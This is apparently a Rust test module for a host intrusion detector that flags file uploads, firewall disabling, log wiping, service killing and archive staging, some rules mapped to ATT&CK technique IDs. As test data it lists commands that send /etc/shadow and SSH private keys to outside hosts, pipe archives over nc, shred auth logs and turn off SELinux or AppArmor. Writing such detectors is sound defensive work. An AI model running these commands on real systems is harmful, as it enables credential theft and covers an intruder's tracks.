    // ---- R2 ---------------------------------------------------------------------------------------------------
    #[test]
    fn upload_atomic_and_negatives() {
        // Atomic T1048.002 (wget --post-file to an external host)
        let u = file_upload("wget --post-file=/tmp/T1048.002-data.txt --timeout=10 --no-check-certificate https://example.com", false).unwrap();
        assert_eq!((u.severity, u.host.as_str()), ("medium", "example.com"));
        // any file, but with a file-transfer option → low
        assert_eq!(file_upload("wget --post-file=/opt/artifact https://example.com", false).unwrap().severity, "low");
        assert_eq!(file_upload("curl -T /home/anna/report.txt https://upload.example.net/x", false).unwrap().severity, "low");
        assert_eq!(file_upload("curl -F file=@/etc/shadow https://203.0.113.9/up", false).unwrap().severity, "high");
        assert_eq!(file_upload("curl --data-binary @/root/.ssh/id_rsa https://collect.example.com", false).unwrap().severity, "high");
        assert_eq!(file_upload("curl -s -X POST --data-binary @/var/tmp/db.sql.gz https://x.example.com/p", false).unwrap().severity, "medium");
        assert_eq!(file_upload("curl -T /var/backups/site.tgz https://x.example.com/p", true).unwrap().severity, "critical");
        assert_eq!(file_upload("sudo -u www-data curl -F x=@/var/www/html/wp-config.php https://x.example.com", true).unwrap().severity, "critical");
        // API calls with a JSON body, internal targets, no file
        for c in ["curl -d @payload.json https://api.example.com/v1/x", "curl -d @/tmp/neg.json https://api.example.com/x", "curl --data-binary @/var/www/html/payload.json https://api.example.com", "curl --data-binary @body.json -H x:y https://api.example.com", "curl -T /tmp/a.tgz http://10.0.0.5/up",
            "curl -T /tmp/a.tgz http://localhost:8080/up", "curl -F f=@/tmp/a.tgz http://192.168.1.10/", "curl -T x https://backup.lan/up", "curl https://example.com/file.tgz -o /tmp/f.tgz",
            "wget https://example.com/x.tgz -O /tmp/x.tgz", "curl -d @- https://api.example.com", "wget --post-data=a=b https://example.com", "curl -T - https://example.com/u",
            "curl -T /tmp/a.tgz http://[fd00::5]/u", "curl -F f=@/tmp/a http://nas/u", "curl -d name=@x https://api.example.com"] {
            assert!(file_upload(c, false).is_none(), "{c}");
        }
        assert_eq!(file_upload("curl --data @/tmp/x.tgz https://x.example.com", false).unwrap().severity, "medium");
        assert!(internal_host("172.16.4.2") && internal_host("100.64.1.1") && !internal_host("172.32.0.1") && !internal_host("100.128.0.1") && internal_host("db.internal") && !internal_host("example.com")); // guard:ok
    }

    // ---- R3 ---------------------------------------------------------------------------------------------------
    #[test]
    fn protection_off_cases() {
        for c in ["ufw --force disable", "sudo ufw --force reset", "ufw default allow incoming", "iptables -t nat -F", "iptables -X", "ip6tables -P INPUT ACCEPT", "iptables --flush; iptables -X",
            "nft flush table inet filter", "nft delete table inet filter", "firewall-cmd --set-default-zone=trusted", "chkconfig iptables off", "update-rc.d fail2ban disable",
            "setenforce Permissive", "aa-teardown", "apparmor_parser -R /etc/apparmor.d/usr.sbin.mysqld", "bash -c ufw --force disable"] {
            assert!(protection_off(c).is_some(), "{c}");
        }
        for c in ["ufw status", "ufw allow 22/tcp", "ufw default deny incoming", "ufw enable", "ufw --force enable", "iptables -L -n", "iptables -A INPUT -p tcp --dport 22 -j ACCEPT", "iptables -P INPUT DROP",
            "iptables-save", "nft list ruleset", "nft add rule inet filter input accept", "firewall-cmd --reload", "firewall-cmd --set-default-zone=public", "chkconfig httpd off", "update-rc.d apache2 disable",
            "setenforce 1", "setenforce Enforcing", "aa-status", "apparmor_parser -r /etc/apparmor.d/x", "echo ufw disable"] {
            assert!(protection_off(c).is_none(), "{c}");
        }
    }

    // ---- R5 ---------------------------------------------------------------------------------------------------
    #[test]
    fn traces_wiped_cases() {
        // Atomic T1070.004 #3 (shred -u of a file) → low; logs → high
        assert_eq!(traces_wiped("shred -u /tmp/victim-shred.txt").map(|x| x.0), Some("low"));
        for c in ["shred -u /var/log/auth.log", "wipe /var/log/wtmp", "srm /root/.bash_history", "truncate -s 0 /var/log/btmp", "truncate --size=0 /var/log/audit/audit.log", "bash -c cat /dev/null > /var/log/syslog",
            "sh -c : > /var/log/lastlog", "dd if=/dev/null of=/var/log/auth.log", "cp /dev/null /var/log/secure", "echo -n > /root/.mysql_history", "sh -c > /var/log/auth.log"] {
            assert_eq!(traces_wiped(c).map(|x| x.0), Some("high"), "{c}");
        }
        for c in ["shred /dev/sdb", "shred -n 1 /dev/sdc1", "truncate -s 0 /var/log/nginx/access.log", "truncate -s 1M /var/log/btmp", "echo hello >> /var/log/auth.log", "echo x > /tmp/y",
            "tail -f /var/log/auth.log", "cat /var/log/syslog > /tmp/s.txt", "logger x 2>/var/log/syslog", "ls > /var/log/myapp.log", "shred", "shred /tmp/a", "rm /var/log/auth.log.1.gz",
            "grep x /var/log/auth.log > out.txt", "dd if=/dev/zero of=/tmp/x bs=1M count=1"] {
            assert!(traces_wiped(c).is_none(), "{c}");
        }
    }

    #[test]
    fn traces_wiped_is_fast_on_long_lines() {
        let line = "x>y".repeat(667); // 2 001 characters
        let wiped = format!("{} > /var/log/auth.log", ": ");
        let t = std::time::Instant::now();
        let n = 2000;
        for _ in 0..n {
            std::hint::black_box(traces_wiped(std::hint::black_box(&line)));
        }
        let per = t.elapsed() / n;
        // generous limit for slow build machines (debug build); the release build needs a few microseconds
        assert!(per < std::time::Duration::from_micros(if cfg!(debug_assertions) { 5000 } else { 100 }), "{per:?}");
        assert!(traces_wiped(&line).is_none());
        // normal detection stays, also in a long line when the redirection is early
        assert!(traces_wiped(&format!("{wiped} {}", "a ".repeat(900))).is_some());
        // non-ASCII at the cut does not panic
        assert!(traces_wiped(&"\u{e4}".repeat(1500)).is_none());
    }

    // ---- R6 ---------------------------------------------------------------------------------------------------
    #[test]
    fn service_killed_cases() {
        let comm = |p: u32| match p {
            1234 => Some("mysqld".to_string()),
            1300 => Some("cron".to_string()),
            1400 => Some("nginx".to_string()),
            1500 => Some("restic".to_string()),
            _ => None,
        };
        for (c, n) in [("killall mysqld", "mysqld"), ("pkill -9 mariadbd", "mariadbd"), ("sudo killall -SIGTERM cron", "cron"), ("pkill -f restic", "restic"), ("killall -9 postgres", "postgres"),
            ("bash -c kill -9 $(pidof mysqld)", "mysqld"), ("sh -c kill `pgrep -f redis-server`", "redis-server"), ("kill -9 1234", "mysqld"), ("/bin/kill -TERM 1300", "cron"), ("sudo kill 1500", "restic"),
            ("pkill -KILL borg", "borg"), ("killall mongod", "mongod")] {
            assert_eq!(service_killed(c, &comm).map(|x| x.0), Some(n.to_string()), "{c}");
        }
        for c in ["killall -HUP mysqld", "pkill -USR1 cron", "kill -HUP 1234", "kill -s HUP 1234", "kill -0 1234", "kill -9 1400", "kill 99999", "kill -9 1", "pkill nginx", "killall node",
            "pkill -f chrome", "kill -9 $(pidof nginx)", "systemctl restart mysqld", "man killall", "echo killall mysqld", "pgrep mysqld", "kill -l", "killall -HUP rsyslogd"] {
            assert!(service_killed(c, &comm).is_none(), "{c}");
        }
    }

    // ---- R7 ---------------------------------------------------------------------------------------------------
    #[test]
    fn archive_chain_cases() {
        let _g = TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        // Atomic T1560.001 #7: tar of a folder into /tmp – not sensitive by itself
        assert!(staged_archive("tar -cvzf /tmp/T1560.001.tar.gz /opt/art/atomics/T1560.001/").is_none());
        for (c, t) in [("tar czf /tmp/h.tgz /home/anna", "/tmp/h.tgz"), ("tar -czf /dev/shm/k.tgz /root/.ssh /etc/ssh", "/dev/shm/k.tgz"), ("zip -r /var/www/html/dl.zip /etc", "/var/www/html/dl.zip"),
            ("tar czf /tmp/db.tgz /var/lib/mysql", "/tmp/db.tgz"), ("tar -czf /tmp/x.tgz dump.sql", "/tmp/x.tgz"), ("sudo tar czf /var/tmp/a.tgz /root /home", "/var/tmp/a.tgz")] {
            assert_eq!(staged_archive(c).as_deref(), Some(t), "{c}");
        }
        for c in ["tar czf /var/backups/etc.tgz /etc", "tar czf /srv/backup/home.tgz /home", "tar czf /tmp/app.tgz /opt/app/src", "tar xzf /tmp/a.tgz -C /home/anna", "tar czf /home/anna/a.tgz /home/anna/docs",
            "tar czf $OUT /etc", "zip -r /tmp/site.zip /var/www/html/static", "tar tzf /tmp/a.tgz"] {
            assert!(staged_archive(c).is_none(), "{c}");
        }
        // chain: only after the archive was staged, and only with an uploader
        forget_staged();
        let none = || None;
        assert!(staged_upload("curl -T /tmp/h.tgz https://x.example.com", &none).is_none(), "nothing staged yet");
        remember_staged("/tmp/h.tgz");
        assert_eq!(staged_upload("curl -T /tmp/h.tgz https://x.example.com", &none).as_deref(), Some("/tmp/h.tgz"));
        assert_eq!(staged_upload("scp /tmp/h.tgz root@203.0.113.9:/in/", &none).as_deref(), Some("/tmp/h.tgz"));
        assert_eq!(staged_upload("cd /tmp && curl -F f=@h.tgz https://x.example.com", &none).as_deref(), Some("/tmp/h.tgz"));
        assert_eq!(staged_upload("nc 203.0.113.9 4444", &|| Some("/tmp/h.tgz".to_string())).as_deref(), Some("/tmp/h.tgz"), "stdin redirect");
        assert!(staged_upload("nc 203.0.113.9 4444", &none).is_none());
        assert!(staged_upload("ls -l /tmp/h.tgz", &none).is_none(), "not an uploader");
        assert!(staged_upload("curl -T /tmp/other.tgz https://x.example.com", &none).is_none(), "another file");
        forget_staged();
        assert!(staged_upload("curl -T /tmp/h.tgz https://x.example.com", &none).is_none());
        // bounded
        for i in 0..100 {
            remember_staged(&format!("/tmp/a{i}.tgz"));
        }
        assert!(STAGED.lock().unwrap().len() <= STAGED_MAX);
        forget_staged();
    }

    #[test]
    fn commands_skip_wrappers() {
        let c = commands("sudo -u www-data env X=1 nohup curl -s https://a.example; ls | grep x");
        assert_eq!(c[0].prog, "curl");
        assert_eq!(c[1].prog, "ls");
        assert_eq!(commands("timeout 5 dig example.com")[0].prog, "dig");
        assert_eq!(commands("bash -c 'killall mysqld'")[0].prog, "killall");
        assert!(commands("").is_empty());
    }
}
